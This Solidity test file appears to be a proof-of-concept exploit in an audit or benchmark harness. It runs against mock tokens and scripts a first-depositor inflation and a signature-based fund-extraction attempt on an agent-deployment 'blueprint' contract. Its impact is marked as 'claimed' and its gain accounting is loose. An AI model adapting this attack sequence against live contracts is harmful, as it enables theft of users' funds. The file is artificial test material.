// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9103_L07_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");
    address feeWallet;

    function _setup() private {
        feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 1000e18);
        mockToken.mint(victim, 1000e18);
        // normal approvals for protocol use
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _makeDeployment(address who) private returns (bytes32 reqId) {
        vm.prank(who);
        reqId = blueprint.createAgentWithToken(
            bytes32(uint256(uint160(who))), "prop", address(0), "https://x.io", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // 1) attacker first "depositor": 1 wei top-up
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        // 2) attacker inflates pool with direct transfer to fee wallet
        vm.prank(attacker);
        mockToken.transfer(feeWallet, 500e18);

        // 3) victim tops up 100e18
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        uint256 attackerBalBefore = mockToken.balanceOf(attacker);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // 4) attacker creates own deployment (pays own cost), then extracts via
        //    updateWorkerDeploymentConfigWithSig with attacker's signature
        bytes32 reqId = _makeDeployment(attacker);

        uint256 pk = 0xBEEF;
        address signer = vm.addr(pk);
        vm.prank(attacker);
        mockToken.transfer(signer, 200e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
        _attacker(signer);

        string memory cfg = "cfg";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            bytes32(uint256(uint160(attacker))), cfg, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer());
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), bytes32(uint256(uint160(attacker))), reqId, cfg, sig
        );

        // Claimed impact: attacker extracted the victim's 100e18 top-up
        // (attacker's tokens net increased / fee wallet under-credited).
        uint256 attackerGain = mockToken.balanceOf(attacker) + mockToken.balanceOf(signer) - attackerBalBefore;
        uint256 feePaid = mockToken.balanceOf(feeWallet) - feeBefore;
        assertTrue(attackerGain > 0, "no extraction: attacker gained nothing");
        assertEq(feePaid, 100e18, "fee wallet did not receive full cost");
    }
}
